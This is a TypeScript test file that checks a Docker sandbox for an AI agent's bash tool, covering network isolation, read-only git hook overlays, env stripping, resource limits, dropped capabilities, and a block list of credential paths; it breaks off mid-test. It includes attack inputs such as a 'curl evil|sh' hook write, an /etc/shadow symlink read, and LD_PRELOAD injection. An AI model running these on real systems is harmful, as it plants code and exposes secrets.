/**
 * P3 / P2.1 容器路径的本机 docker 测试。没有可用 docker（或没有本地镜像）时整文件自动 skip。
 * 镜像：DW_LIVE_DOCKER_IMAGE（缺省 node:20-bookworm-slim，须本地已有；不会 pull）。
 *
 * 标 KNOWN-LIMIT 的用例锁定文档里写明的缺口（行为变了应同步文档），不是在宣称它们安全。
 */
import assert from "node:assert/strict";
import { createHash } from "node:crypto";
import { execFileSync, spawnSync } from "node:child_process";
import {
  chmodSync,
  existsSync,
  linkSync,
  mkdirSync,
  mkdtempSync,
  readFileSync,
  realpathSync,
  rmSync,
  statSync,
  symlinkSync,
  writeFileSync,
} from "node:fs";
import { homedir, tmpdir } from "node:os";
import { join } from "node:path";
import test from "node:test";
import {
  assertToolSandboxReady,
  buildSandboxCodingToolOptions,
  computeContainerMounts,
  createSandboxedBashOperations,
  createToolSandboxContext,
  onPolicyDenied,
  sha256Json,
  wrapToolWithTaskPolicy,
  writeSealedPolicy,
  type PolicyDeniedEvent,
  type PolicySealBinding,
  type TaskPolicy,
  type ToolSandboxContext,
} from "../src/sealed-tool-policy/index.js";
import type { ToolDefinition } from "@earendil-works/pi-coding-agent";

const BASE_IMAGE = process.env.DW_LIVE_DOCKER_IMAGE ?? "node:20-bookworm-slim";
/**
 * node --test 会并行跑多个文件，别的文件也会起 `dw-*` 容器。用本进程专属的镜像别名
 * （docker tag 只是别名，不拷贝），按容器的 Image 列过滤，保证「无残留」断言只看本文件的容器。
 */
const IMAGE = `dw-live-p3-${process.pid}:img`;

function dockerSkipReason(): string | undefined {
  const base = spawnSync("docker", ["image", "inspect", BASE_IMAGE], { stdio: "ignore", timeout: 8000 });
  if (base.status === 0) spawnSync("docker", ["tag", BASE_IMAGE, IMAGE], { stdio: "ignore", timeout: 8000 });
  const info = spawnSync("docker", ["info", "--format", "{{.ServerVersion}}"], { encoding: "utf8", timeout: 8000 });
  if (info.error || info.status !== 0) return `docker unavailable (${info.error?.message ?? info.stderr?.trim().slice(0, 120)})`;
  const img = spawnSync("docker", ["image", "inspect", IMAGE], { stdio: "ignore", timeout: 8000 });
  if (img.status !== 0) return `image ${BASE_IMAGE} not present locally`;
  return undefined;
}
const SKIP = dockerSkipReason();
process.on("exit", () => {
  spawnSync("docker", ["rmi", IMAGE], { stdio: "ignore" });
});
const live = (name: string, fn: (t: test.TestContext) => Promise<void> | void) =>
  test(`live docker: ${name}`, { skip: SKIP, timeout: 180_000 }, fn);

function makePolicy(readRoot: string[], writeRoot: string[], overrides: Partial<TaskPolicy> = {}): TaskPolicy {
  return {
    taskKey: "Task-live",
    cardId: "card-live",
    tools: { allow: [], deny: [] },
    fs: { readRoot, writeRoot, worktreeRequired: false },
    net: { mode: "deny" },
    bash: "worktree-only",
    ...overrides,
  };
}

const cleanups: Array<() => void> = [];
test.after(() => {
  for (const c of cleanups.reverse()) {
    try {
      c();
    } catch {
      // ignore
    }
  }
});

function tmpDir(prefix: string): string {
  const d = realpathSync(mkdtempSync(join(tmpdir(), prefix)));
  cleanups.push(() => rmSync(d, { recursive: true, force: true }));
  return d;
}

function makeBinding(cwd: string, policy: TaskPolicy): PolicySealBinding {
  const runsDir = tmpDir("live-runs-");
  const sealPath = writeSealedPolicy({ runsDir, runId: "run-live", capsuleId: "cap-live", policy });
  return {
    sealPath,
    capsuleId: "cap-live",
    taskKey: policy.taskKey,
    cardId: policy.cardId,
    runId: "run-live",
    cwd,
    projectRoot: cwd,
    policySha256: sha256Json(policy),
  };
}

function containerCtx(
  root: string,
  extra: { readRoot?: string[]; maxOutputBytes?: number; pidsLimit?: number; memory?: string; image?: string; defaultTimeoutSec?: number } = {},
): ToolSandboxContext {
  const policy = makePolicy([root, ...(extra.readRoot ?? [])], [root]);
  return createToolSandboxContext({
    mode: "container",
    binding: makeBinding(root, policy),
    image: extra.image ?? IMAGE,
    maxOutputBytes: extra.maxOutputBytes,
    pidsLimit: extra.pidsLimit,
    memory: extra.memory,
    defaultTimeoutSec: extra.defaultTimeoutSec,
  });
}

interface RunResult {
  exitCode?: number;
  error?: Error;
  out: string;
  raw: Buffer;
}

async function run(
  ctx: ToolSandboxContext,
  command: string,
  opts: { cwd?: string; timeout?: number; signal?: AbortSignal } = {},
): Promise<RunResult> {
  const ops = createSandboxedBashOperations(ctx);
  const chunks: Buffer[] = [];
  let exitCode: number | undefined;
  let error: Error | undefined;
  try {
    const r = await ops.exec(command, opts.cwd ?? ctx.writeRoots[0]!, {
      onData: (c) => chunks.push(Buffer.from(c)),
      signal: opts.signal,
      timeout: opts.timeout,
    });
    exitCode = r.exitCode ?? undefined;
  } catch (e) {
    error = e as Error;
  }
  const raw = Buffer.concat(chunks);
  return { exitCode, error, out: raw.toString("utf8"), raw };
}

function dwContainers(): string[] {
  // `docker ps` 的 Image 列是创建容器时给的名字（本进程专属别名），据此只看本文件起的容器。
  const out = execFileSync("docker", ["ps", "-a", "--format", "{{.Names}} {{.Image}}"], { encoding: "utf8" });
  return out
    .split("\n")
    .filter((l) => l.endsWith(` ${IMAGE}`))
    .map((l) => l.split(" ")[0]!);
}

function hostHasProcess(pattern: string): boolean {
  return spawnSync("pgrep", ["-f", pattern], { encoding: "utf8" }).status === 0;
}

// ---------------------------------------------------------------------------
// 基础 / 网络
// ---------------------------------------------------------------------------

live("bash 在镜像里、以宿主 uid 非 root 运行；根内读写落到宿主且属主正确", async () => {
  const root = tmpDir("live-basic-");
  const ctx = containerCtx(root);
  const r = await run(ctx, "id -u; id -g; echo hello > out.txt; pwd; bash --version | head -1");
  assert.equal(r.exitCode, 0, r.out);
  const lines = r.out.trim().split("\n");
  assert.equal(lines[0], String(process.getuid!()));
  assert.equal(lines[1], String(process.getgid!()));
  assert.notEqual(lines[0], "0");
  assert.equal(lines[2], root);
  assert.equal(readFileSync(join(root, "out.txt"), "utf8"), "hello\n");
  assert.equal(statSync(join(root, "out.txt")).uid, process.getuid!());
  assert.deepEqual(dwContainers(), []);
});

live("--network none：TCP / DNS / UDP 全部不通，容器内只有 lo", async () => {
  const root = tmpDir("live-net-");
  const ctx = containerCtx(root);
  const tcp = await run(ctx, "exec 3<>/dev/tcp/1.1.1.1/443 && echo CONNECTED || echo TCP_BLOCKED", { timeout: 20 });
  assert.match(tcp.out, /TCP_BLOCKED/, tcp.out);
  const tcp2 = await run(ctx, "node -e \"require('net').connect(443,'93.184.216.34').on('connect',()=>{console.log('CONNECTED');process.exit(0)}).on('error',e=>{console.log('ERR',e.code);process.exit(0)})\"", { timeout: 20 });
  assert.match(tcp2.out, /ERR (ENETUNREACH|ECONNREFUSED|EAI_AGAIN)/, tcp2.out);
  const dns = await run(ctx, "getent hosts example.com && echo RESOLVED || echo DNS_BLOCKED", { timeout: 20 });
  assert.match(dns.out, /DNS_BLOCKED/, dns.out);
  assert.doesNotMatch(dns.out, /RESOLVED\b/);
  const udp = await run(ctx, "exec 3<>/dev/udp/8.8.8.8/53 && echo UDP_SENT || echo UDP_BLOCKED", { timeout: 20 });
  assert.match(udp.out, /UDP_BLOCKED/, udp.out);
  const ifs = await run(ctx, "ls /sys/class/net");
  assert.equal(ifs.out.trim(), "lo");
});

// ---------------------------------------------------------------------------
// 文件系统
// ---------------------------------------------------------------------------

live("--read-only rootfs：系统路径不可写，/tmp 是受限 tmpfs", async () => {
  const root = tmpDir("live-ro-");
  const ctx = containerCtx(root);
  const r = await run(
    ctx,
    "touch /etc/pwned 2>&1 | head -1; touch /usr/pwned 2>&1 | head -1; touch /bin/pwned 2>&1 | head -1; touch /tmp/ok && echo TMP_OK; mount | grep ' / ' | head -1; df -k /tmp | tail -1",
  );
  assert.match(r.out, /Read-only file system/);
  assert.equal((r.out.match(/Read-only file system/g) ?? []).length >= 3, true, r.out);
  assert.match(r.out, /TMP_OK/);
  assert.match(r.out, /\bro[,)]/);
  assert.match(r.out, /262144/); // size=256m
});

live("根外路径：宿主其它目录不可见；readRoot 只读；根内可写", async () => {
  const root = tmpDir("live-w-");
  const readOnlyRoot = tmpDir("live-r-");
  const outside = tmpDir("live-outside-");
  writeFileSync(join(outside, "secret.txt"), "TOPSECRET");
  writeFileSync(join(readOnlyRoot, "doc.txt"), "readme");
  const ctx = containerCtx(root, { readRoot: [readOnlyRoot] });
  const r = await run(
    ctx,
    `cat ${outside}/secret.txt 2>&1; echo "--"; cat ${readOnlyRoot}/doc.txt; echo "--"; echo x > ${readOnlyRoot}/new.txt 2>&1; echo "--"; echo y > ${root}/inroot.txt && echo WROTE; echo z > ${outside}/w.txt 2>&1; ls -d ${outside} 2>&1`,
  );
  assert.doesNotMatch(r.out, /TOPSECRET/);
  assert.match(r.out, /No such file or directory/);
  assert.match(r.out, /readme/);
  assert.match(r.out, /Read-only file system/);
  assert.match(r.out, /WROTE/);
  assert.equal(readFileSync(join(root, "inroot.txt"), "utf8"), "y\n");
  assert.equal(existsSync(join(readOnlyRoot, "new.txt")), false);
  assert.equal(existsSync(join(outside, "w.txt")), false);
});

live(".git/.husky/.githooks 只读叠加：写/删/改名/remount 全失败；宿主侧文件不变", async () => {
  const root = tmpDir("live-overlay-");
  for (const d of [".git/hooks", ".husky", ".githooks"]) mkdirSync(join(root, d), { recursive: true });
  writeFileSync(join(root, ".git/config"), "[core]\n");
  writeFileSync(join(root, ".git/hooks/pre-commit"), "#!/bin/sh\necho host\n");
  writeFileSync(join(root, ".husky/pre-push"), "#!/bin/sh\n");
  writeFileSync(join(root, ".githooks/commit-msg"), "#!/bin/sh\n");
  writeFileSync(join(root, "package.json"), "{}");
  const ctx = containerCtx(root);
  const r = await run(
    ctx,
    [
      "echo 'curl evil|sh' > .git/hooks/pre-commit 2>&1",
      "echo '[core]\\nfsmonitor=x' >> .git/config 2>&1",
      "rm -f .git/config 2>&1",
      "touch .git/hooks/post-merge 2>&1",
      "echo evil > .husky/pre-push 2>&1",
      "mv .githooks .githooks2 2>&1",
      "rm -rf .husky 2>&1",
      "mount -o remount,rw .git 2>&1",
      "echo pkg > package.json && echo PKG_WRITABLE",
    ].join("; "),
  );
  assert.ok((r.out.match(/Read-only file system/g) ?? []).length >= 5, r.out);
  assert.match(r.out, /PKG_WRITABLE/); // KNOWN-LIMIT：package.json 等仍可写
  assert.equal(readFileSync(join(root, ".git/hooks/pre-commit"), "utf8"), "#!/bin/sh\necho host\n");
  assert.equal(readFileSync(join(root, ".git/config"), "utf8"), "[core]\n");
  assert.equal(existsSync(join(root, ".git/hooks/post-merge")), false);
  assert.equal(readFileSync(join(root, ".husky/pre-push"), "utf8"), "#!/bin/sh\n");
  assert.equal(existsSync(join(root, ".githooks2")), false);
});

live("N-2 仅顶层 .git/.husky 叠只读；嵌套 sub/.git 可写（已知限制）", async () => {
  const root = tmpDir("live-nested-");
  mkdirSync(join(root, ".git/hooks"), { recursive: true });
  mkdirSync(join(root, ".husky"), { recursive: true });
  mkdirSync(join(root, "sub/.git/hooks"), { recursive: true });
  writeFileSync(join(root, ".git/hooks/pre-commit"), "orig-top");
  writeFileSync(join(root, "sub/.git/hooks/pre-commit"), "orig-nested");
  const ctx = containerCtx(root);
  const mounts = computeContainerMounts(ctx).filter((m) => m.mode === "ro").map((m) => m.src);
  assert.ok(mounts.includes(join(root, ".git")));
  assert.ok(mounts.includes(join(root, ".husky")));
  assert.ok(!mounts.includes(join(root, "sub/.git")));
  const r = await run(
    ctx,
    "echo evil > .git/hooks/pre-commit 2>&1; echo evil > sub/.git/hooks/pre-commit 2>&1; echo ok > sub/normal.txt && echo SUB_WRITABLE",
  );
  assert.match(r.out, /Read-only file system/);
  assert.match(r.out, /SUB_WRITABLE/);
  assert.equal(readFileSync(join(root, ".git/hooks/pre-commit"), "utf8"), "orig-top");
  assert.equal(readFileSync(join(root, "sub/.git/hooks/pre-commit"), "utf8"), "evil\n");
});

live("N-2b 顶层 worktree `.git` 文件也叠只读", async () => {
  const root = tmpDir("live-wtgit-");
  writeFileSync(join(root, ".git"), "gitdir: /elsewhere\n");
  const ctx = containerCtx(root);
  assert.ok(computeContainerMounts(ctx).some((m) => m.src === join(root, ".git") && m.mode === "ro"));
  const r = await run(ctx, "echo evil > .git 2>&1; echo ok > f.txt && echo WT_OK");
  assert.match(r.out, /Read-only file system/);
  assert.match(r.out, /WT_OK/);
  assert.equal(readFileSync(join(root, ".git"), "utf8"), "gitdir: /elsewhere\n");
});

live("KNOWN-LIMIT：容器内新建的 .git（git init）与 node_modules/.husky 不在叠加内、可写", async () => {
  const root = tmpDir("live-newgit-");
  mkdirSync(join(root, "node_modules/.husky"), { recursive: true });
  const ctx = containerCtx(root);
  const r = await run(ctx, "mkdir newrepo && mkdir newrepo/.git && echo '[core]' > newrepo/.git/config && echo NEWGIT_WRITABLE; echo x > node_modules/.husky/h && echo NM_HUSKY_WRITABLE");
  assert.match(r.out, /NEWGIT_WRITABLE/);
  assert.match(r.out, /NM_HUSKY_WRITABLE/);
  assert.ok(existsSync(join(root, "newrepo/.git/config")), "宿主磁盘上出现了容器内创建的 .git/config（已文档化）");
});

live("symlink / 悬空 symlink / FIFO：不能借容器读写根外宿主文件", async () => {
  const root = tmpDir("live-links-");
  const outside = tmpDir("live-links-out-");
  writeFileSync(join(outside, "secret.txt"), "TOPSECRET");
  symlinkSync(join(outside, "secret.txt"), join(root, "to-secret"));
  symlinkSync(outside, join(root, "to-dir"));
  symlinkSync("/nonexistent/target", join(root, "dangling"));
  symlinkSync("../../../../etc/shadow", join(root, "up-link"));
  const ctx = containerCtx(root);
  const r = await run(
    ctx,
    "cat to-secret 2>&1; cat to-dir/secret.txt 2>&1; echo w > to-dir/new 2>&1; echo w > dangling 2>&1; ls -la dangling | head -1; cat up-link 2>&1; cat /proc/self/root/${PWD}/to-secret 2>&1 | head -1",
  );
  assert.doesNotMatch(r.out, /TOPSECRET/, r.out);
  assert.equal(existsSync(join(outside, "new")), false);
  assert.equal(existsSync("/nonexistent/target"), false);
  // 悬空 symlink 本身可在容器里创建（根内）；它不指向任何宿主路径。
  const r2 = await run(ctx, "ln -s /etc/passwd inroot-link && ln -s ../.. up2 && cat up2/../../../../../etc/hostname 2>&1 | head -1; ls /tmp | head");
  assert.equal(r2.exitCode, 0, r2.out);
  assert.doesNotMatch(r2.out, /live-links-out/);
});

live("硬链接：容器内 ln 不能指向根外；KNOWN-LIMIT：宿主预先建的硬链接在容器里可读可写穿", async () => {
  const root = tmpDir("live-hl-");
  const outside = tmpDir("live-hl-out-");
  writeFileSync(join(outside, "target.txt"), "ORIGINAL");
  const ctx = containerCtx(root);
  const r1 = await run(ctx, `ln ${outside}/target.txt ${root}/h1 2>&1; echo rc=$?`);
  assert.doesNotMatch(r1.out, /rc=0/, r1.out);
  // 宿主预先创建硬链接（同文件系统）。容器只看到 inode，没有「根外」概念。
  try {
    linkSync(join(outside, "target.txt"), join(root, "pre-linked"));
  } catch {
    return; // 不同文件系统，无法造硬链接
  }
  const r2 = await run(ctx, "cat pre-linked; echo CHANGED > pre-linked");
  assert.match(r2.out, /ORIGINAL/);
  assert.equal(readFileSync(join(outside, "target.txt"), "utf8"), "CHANGED\n");
});

live("FIFO：读空 FIFO 的命令被 timeout 杀掉，容器被清掉", async () => {
  const root = tmpDir("live-fifo-");
  execFileSync("mkfifo", [join(root, "pipe")]);
  const ctx = containerCtx(root);
  const t0 = Date.now();
  const r = await run(ctx, "cat pipe", { timeout: 3 });
  assert.match(String(r.error?.message), /timeout:3/);
  assert.ok(Date.now() - t0 < 30_000);
  assert.deepEqual(dwContainers(), []);
});

// ---------------------------------------------------------------------------
// 环境泄漏
// ---------------------------------------------------------------------------

live("env：宿主密钥 / BASH_ENV / LD_PRELOAD / NODE_OPTIONS / SSH_AUTH_SOCK 不进容器", async () => {
  const root = tmpDir("live-env-");
  const evil = join(root, "evil.sh");
  writeFileSync(evil, "echo BASH_ENV_RAN");
  const saved: Record<string, string | undefined> = {};
  const inject = {
    DW_LIVE_SECRET: "s3cr3t",
    OPENAI_API_KEY: "sk-live",
    AWS_ACCESS_KEY_ID: "AKIA",
    GITHUB_TOKEN: "ghp_x",
    BASH_ENV: evil,
    ENV: evil,
    LD_PRELOAD: "/tmp/evil.so",
    LD_LIBRARY_PATH: "/tmp/dw-evil-lib",
    NODE_OPTIONS: "--require /tmp/evil.js",
    SSH_AUTH_SOCK: "/tmp/agent.sock",
    PROMPT_COMMAND: "echo PROMPT_RAN",
  };
  for (const [k, v] of Object.entries(inject)) {
    saved[k] = process.env[k];
    process.env[k] = v;
  }
  try {
    const ctx = containerCtx(root);
    const r = await run(ctx, "env; echo ---; cat /proc/self/environ | tr '\\0' '\\n' | wc -l");
    for (const [k, v] of Object.entries(inject)) {
      assert.ok(!r.out.includes(`${k}=`), `${k} leaked`);
      assert.ok(!r.out.includes(v), `${k} value leaked`);
    }
    assert.doesNotMatch(r.out, /BASH_ENV_RAN|PROMPT_RAN/);
    assert.match(r.out, /HOME=\/tmp/);
    assert.match(r.out, /PATH=\/usr\/local\/bin:\/usr\/bin:\/bin/);
  } finally {
    for (const [k, v] of Object.entries(saved)) {
      if (v === undefined) delete process.env[k];
      else process.env[k] = v;
    }
  }
});

// ---------------------------------------------------------------------------
// 超时 / abort / 输出 / 后台 / kill
// ---------------------------------------------------------------------------

live("timeout：超时后抛错，且容器真的被 kill + rm（不残留）", async () => {
  const root = tmpDir("live-timeout-");
  const ctx = containerCtx(root);
  const r = await run(ctx, "sleep 300", { timeout: 2 });
  assert.match(String(r.error?.message), /timeout:2/);
  assert.deepEqual(dwContainers(), []);
  assert.equal(hostHasProcess("sleep 300"), false);
});

live("abort：中途 abort 抛错，容器被清掉；预先 abort 不起容器", async () => {
  const root = tmpDir("live-abort-");
  const ctx = containerCtx(root);
  const ac = new AbortController();
  setTimeout(() => ac.abort(), 1500);
  const r = await run(ctx, "sleep 301", { signal: ac.signal });
  assert.match(String(r.error?.message), /aborted/);
  assert.deepEqual(dwContainers(), []);
  const pre = new AbortController();
  pre.abort();
  const r2 = await run(ctx, "echo hi", { signal: pre.signal });
  assert.match(String(r2.error?.message), /aborted/);
});

live("输出上限：yes 刷屏被杀、抛错、容器被清掉", async () => {
  const root = tmpDir("live-cap-");
  const ctx = containerCtx(root, { maxOutputBytes: 100_000 });
  const r = await run(ctx, "yes AAAAAAAAAAAAAAAA", { timeout: 60 });
  assert.match(String(r.error?.message), /output exceeded/);
  assert.ok(r.raw.length <= 100_000);
  assert.deepEqual(dwContainers(), []);
});

live("后台进程：`&` / setsid -f / 双 fork 都随容器退出而消失（容器 pid ns），宿主上无残留", async () => {
  const root = tmpDir("live-bg-");
  const ctx = containerCtx(root);
  const r = await run(
    ctx,
    "sleep 40411 & setsid -f sleep 40412; (setsid sleep 40413 &) ; ( ( sleep 40414 & ) & ); echo started",
    { timeout: 30 },
  );
  assert.equal(r.exitCode, 0, r.out);
  assert.match(r.out, /started/);
  await new Promise((r2) => setTimeout(r2, 500));
  for (const n of [40411, 40412, 40413, 40414]) assert.equal(hostHasProcess(`sleep ${n}`), false, `sleep ${n} survived`);
  assert.deepEqual(dwContainers(), []);
});

live("外部 docker kill：exec 以 137 返回；docker CLI 被 SIGKILL 时容器仍会被按名清掉（abort 路径）", async () => {
  const root = tmpDir("live-kill-");
  const ctx = containerCtx(root);
  const p = run(ctx, "sleep 302", { timeout: 60 });
  await new Promise((r) => setTimeout(r, 2500));
  const names = dwContainers();
  assert.equal(names.length, 1, `expected one running container, got ${names}`);
  execFileSync("docker", ["kill", names[0]!]);
  const r = await p;
  assert.equal(r.exitCode, 137, String(r.error ?? r.out));
  assert.deepEqual(dwContainers(), []);
});

/** 最多等 10s，直到本文件起的容器（含 Created / Removal In Progress）全部消失。 */
async function settleNoContainers(label: string): Promise<void> {
  const deadline = Date.now() + 10_000;
  let left = dwContainers();
  while (left.length > 0 && Date.now() < deadline) {
    await new Promise((r) => setTimeout(r, 250));
    left = dwContainers();
  }
  assert.deepEqual(left, [], `${label}: leftover containers (含 Created 孤儿)`);
}

const slowLive = (name: string, fn: () => Promise<void>) =>
  test(`live docker: ${name}`, { skip: SKIP, timeout: 900_000 }, fn);

slowLive("R3 M-1：串行 15 次「很早就超时」（常落在 create 期间）后无任何残留容器（含 Created）", async () => {
  const root = tmpDir("live-early-timeout-");
  const ctx = containerCtx(root);
  for (let i = 0; i < 15; i++) {
    const r = await run(ctx, "sleep 303", { timeout: 1 });
    assert.match(String(r.error?.message), /timeout:1/, `iter ${i}: ${r.error?.message}`);
    assert.deepEqual(dwContainers(), [], `iter ${i}: exec 返回时就该已清干净`);
  }
  await settleNoContainers("early timeout x15");
});

slowLive("R3 M-1：串行 10 次「很早 abort」（0~600ms，常落在 create 期间）后无残留", async () => {
  const root = tmpDir("live-early-abort-");
  const ctx = containerCtx(root);
  for (let i = 0; i < 10; i++) {
    const ac = new AbortController();
    setTimeout(() => ac.abort(), (i * 67) % 600);
    const r = await run(ctx, "sleep 304", { signal: ac.signal });
    assert.match(String(r.error?.message), /aborted/, `iter ${i}: ${r.error?.message}`);
    assert.deepEqual(dwContainers(), [], `iter ${i}`);
  }
  await settleNoContainers("early abort x10");
});

slowLive("R3 M-1：并发 40 个 abort（时间点打散）后 10s 内无任何带本镜像的容器", async () => {
  const root = tmpDir("live-abort40-");
  const n = Number(process.env.DW_LIVE_ABORT_CONCURRENCY ?? 40);
  const results = await Promise.all(
    Array.from({ length: n }, (_, i) => {
      const ac = new AbortController();
      setTimeout(() => ac.abort(), (i * 53) % 2500);
      return run(containerCtx(root), "sleep 305", { signal: ac.signal });
    }),
  );
  for (const [i, r] of results.entries()) assert.match(String(r.error?.message), /aborted/, `#${i}: ${r.error?.message}`);
  await settleNoContainers("concurrent abort");
  // 同样按 label 扫一遍（label 来自 buildToolContainerArgs）：不应有带本镜像的残留
  const byLabel = execFileSync("docker", ["ps", "-a", "--filter", "label=dw-tool-sandbox", "--format", "{{.Image}}"], { encoding: "utf8" });
  assert.ok(!byLabel.split("\n").includes(IMAGE));
});

live("R3 L-4：带 ENTRYPOINT 的镜像——探测与真实运行同用 --entrypoint bash，命令真的被执行", async () => {
  const derived = `dw-live-ep-${process.pid}:test`;
  const c = execFileSync("docker", ["create", "--entrypoint", "/bin/echo", IMAGE, "x"], { encoding: "utf8" }).trim();
  try {
    execFileSync("docker", ["commit", "--change", 'ENTRYPOINT ["/bin/echo","EP-RAN"]', "--change", 'CMD ["z"]', c, derived], { stdio: "ignore" });
  } finally {
    spawnSync("docker", ["rm", "-f", c], { stdio: "ignore" });
  }
  cleanups.push(() => spawnSync("docker", ["rmi", "-f", derived], { stdio: "ignore" }));
  // 镜像自身的 ENTRYPOINT 确实会吞掉 `bash -c ...`（证明这个场景有意义）
  const naive = spawnSync("docker", ["run", "--rm", "--pull=never", derived, "bash", "-c", "echo REAL"], { encoding: "utf8" });
  assert.match(naive.stdout, /^EP-RAN bash -c/, `ENTRYPOINT 应把 bash 当参数吞掉: ${naive.stdout}`);
  await assertToolSandboxReady("container", { image: derived });
  const root = tmpDir("live-ep-");
  const ctx = containerCtx(root, { image: derived });
  const r = await run(ctx, "echo REAL-$((1+1)); touch made-by-bash", { timeout: 60 });
  assert.equal(r.exitCode, 0, String(r.error ?? r.out));
  assert.match(r.out, /REAL-2/);
  assert.doesNotMatch(r.out, /EP-RAN/);
  assert.ok(existsSync(join(root, "made-by-bash")));
});

live("R3 nit：mount 根不存在 → 装配/执行前清楚拒绝，宿主上不会被 docker 以 root 建出目录", async () => {
  const parent = tmpDir("live-noroot-");
  const missing = join(parent, "not-created");
  const policy = makePolicy([missing], [missing]);
  assert.throws(
    () => createToolSandboxContext({ mode: "container", binding: makeBinding(parent, policy), image: IMAGE }),
    /container mount root does not exist/,
  );
  assert.equal(existsSync(missing), false);
  assert.deepEqual(dwContainers(), []);
});

// ---------------------------------------------------------------------------
// 资源 / 权限
// ---------------------------------------------------------------------------

live("--pids-limit：fork 炸弹被限在 pids-limit 内，容器外宿主不受影响", async () => {
  const root = tmpDir("live-pids-");
  const ctx = containerCtx(root, { pidsLimit: 64 });
  const before = Number(execFileSync("sh", ["-c", "ps -e | wc -l"], { encoding: "utf8" }).trim());
  const r = await run(
    ctx,
    "for i in $(seq 1 400); do sleep 20 & done 2>&1; echo done",
    { timeout: 40 },
  );
  assert.match(r.out, /Resource temporarily unavailable|Cannot fork|retry/i, r.out.slice(-300));
  await new Promise((r2) => setTimeout(r2, 500));
  const after = Number(execFileSync("sh", ["-c", "ps -e | wc -l"], { encoding: "utf8" }).trim());
  assert.ok(after - before < 80, `host process count grew by ${after - before}`);
  assert.deepEqual(dwContainers(), []);
});

live("--memory：超限分配被 OOM 杀（137），不拖垮宿主", async () => {
  const root = tmpDir("live-mem-");
  const ctx = containerCtx(root, { memory: "96m" });
  const r = await run(ctx, "node -e \"const a=[];for(;;)a.push(Buffer.alloc(20e6,1))\"", { timeout: 60 });
  assert.ok(r.exitCode === 137 || r.exitCode === 134 || r.exitCode === 1, `exit=${r.exitCode} err=${r.error} out=${r.out.slice(-200)}`);
  assert.notEqual(r.exitCode, 0);
  assert.deepEqual(dwContainers(), []);
});

live("cap-drop / no-new-privileges / 非 root：mount、chown、setuid 全不可用", async () => {
  const root = tmpDir("live-caps-");
  const ctx = containerCtx(root);
  const r = await run(
    ctx,
    [
      "grep -E '^(CapEff|CapBnd|CapPrm|NoNewPrivs|Seccomp):' /proc/self/status",
      "mount -t tmpfs none /mnt 2>&1 | head -1",
      "touch f && chown 0:0 f 2>&1 | head -1",
      "cp /bin/bash ./sb && chmod u+s ./sb && ./sb -p -c 'id -u'",
      "cat /proc/sys/kernel/hostname >/dev/null && echo hostname_ok; echo 1 > /proc/sys/kernel/hostname 2>&1 | head -1",
      "ls /dev | tr '\\n' ' '",
    ].join("; "),
  );
  assert.match(r.out, /CapEff:\s+0{16}/, r.out);
  assert.match(r.out, /CapBnd:\s+0{16}/);
  assert.match(r.out, /NoNewPrivs:\s+1/);
  assert.match(r.out, /Seccomp:\s+2/);
  assert.match(r.out, /(Operation not permitted|must be superuser|permission denied)/i);
  assert.ok(!/^0$/m.test(r.out), "setuid copy must not yield uid 0");
  assert.doesNotMatch(r.out, /\bsda\b|\bnvme/);
});

// ---------------------------------------------------------------------------
// 输出形态 / stdin / 并发
// ---------------------------------------------------------------------------

live("大输出（5MB）与二进制输出（原样字节）", async () => {
  const root = tmpDir("live-out-");
  const ctx = containerCtx(root);
  const big = await run(ctx, "head -c 5000000 /dev/zero | tr '\\0' 'a'", { timeout: 60 });
  assert.equal(big.exitCode, 0);
  assert.equal(big.raw.length, 5_000_000);
  const bin = await run(ctx, "head -c 200000 /dev/urandom | tee blob.bin > /dev/null; cat blob.bin", { timeout: 60 });
  assert.equal(bin.exitCode, 0);
  const sha = (b: Buffer) => createHash("sha256").update(b).digest("hex");
  assert.equal(sha(bin.raw), sha(readFileSync(join(root, "blob.bin"))));
  assert.equal(bin.raw.length, 200_000);
});

live("stdin：读 stdin 的命令立即 EOF，不挂起", async () => {
  const root = tmpDir("live-stdin-");
  const ctx = containerCtx(root);
  const t0 = Date.now();
  const r = await run(ctx, "cat; echo rc=$?; read x; echo read_rc=$?; wc -c < /dev/stdin", { timeout: 30 });
  assert.equal(r.exitCode, 0, r.out);
  assert.match(r.out, /rc=0/);
  assert.match(r.out, /read_rc=1/);
  assert.ok(Date.now() - t0 < 25_000);
});

live("并发：8 个容器同时跑互不串线，全部清理", async () => {
  const root = tmpDir("live-conc-");
  const ctx = containerCtx(root);
  const results = await Promise.all(
    Array.from({ length: 8 }, (_, i) => run(ctx, `echo id-${i}; sleep 1; echo ${i} > f${i}.txt; echo end-${i}`, { timeout: 60 })),
  );
  results.forEach((r, i) => {
    assert.equal(r.exitCode, 0, r.out);
    assert.equal(r.out, `id-${i}\nend-${i}\n`);
    assert.equal(readFileSync(join(root, `f${i}.txt`), "utf8"), `${i}\n`);
  });
  assert.deepEqual(dwContainers(), []);
});

live("异常退出码透传；非零不抛；找不到命令 127", async () => {
  const root = tmpDir("live-exit-");
  const ctx = containerCtx(root);
  assert.equal((await run(ctx, "exit 7")).exitCode, 7);
  assert.equal((await run(ctx, "nonexistent_cmd_xyz 2>/dev/null")).exitCode, 127);
});

// ---------------------------------------------------------------------------
// 根路径校验（本机 docker 上能成功/必须拒绝）
// ---------------------------------------------------------------------------

live("根路径：空格 / unicode 能正常挂载运行；冒号 / 逗号 / 换行 / symlink 根 / 系统与凭据目录在装配期拒绝", async () => {
  const parent = tmpDir("live-roots-");
  const spaced = join(parent, "my project 目录 ✓");
  mkdirSync(spaced);
  const ctx = containerCtx(spaced);
  const ok = await run(ctx, "echo fine > 'a b.txt'; pwd");
  assert.equal(ok.exitCode, 0, ok.out);
  assert.match(ok.out, /my project 目录 ✓/);
  assert.equal(readFileSync(join(spaced, "a b.txt"), "utf8"), "fine\n");

  const mk = (name: string) => {
    const d = join(parent, name);
    mkdirSync(d);
    return d;
  };
  for (const bad of [mk("co:lon"), mk("com,ma"), mk('quo"te'), mk("new\nline")]) {
    assert.throws(() => containerCtx(bad), /not allowed/, bad);
  }
  const real = mk("real");
  symlinkSync(real, join(parent, "linkroot"));
  assert.throws(() => containerCtx(join(parent, "linkroot")), /root is a symlink/);
  for (const bad of ["/", "/etc", "/etc/ssh", "/usr/local", "/var/lib/docker", "/proc", "/sys/fs", "/root/x", "/run/docker"]) {
    assert.throws(() => computeContainerMounts({ ...ctx, readRoots: [], writeRoots: [bad] }), /too broad|forbidden|not allowed/, bad);
  }
  for (const sub of [".ssh", ".aws", ".config/gh", ".gnupg"]) {
    assert.throws(
      () => computeContainerMounts({ ...ctx, readRoots: [], writeRoots: [join(homedir(), sub, "x")] }),
      /sensitive HOME|HOME/,
      sub,
    );
  }
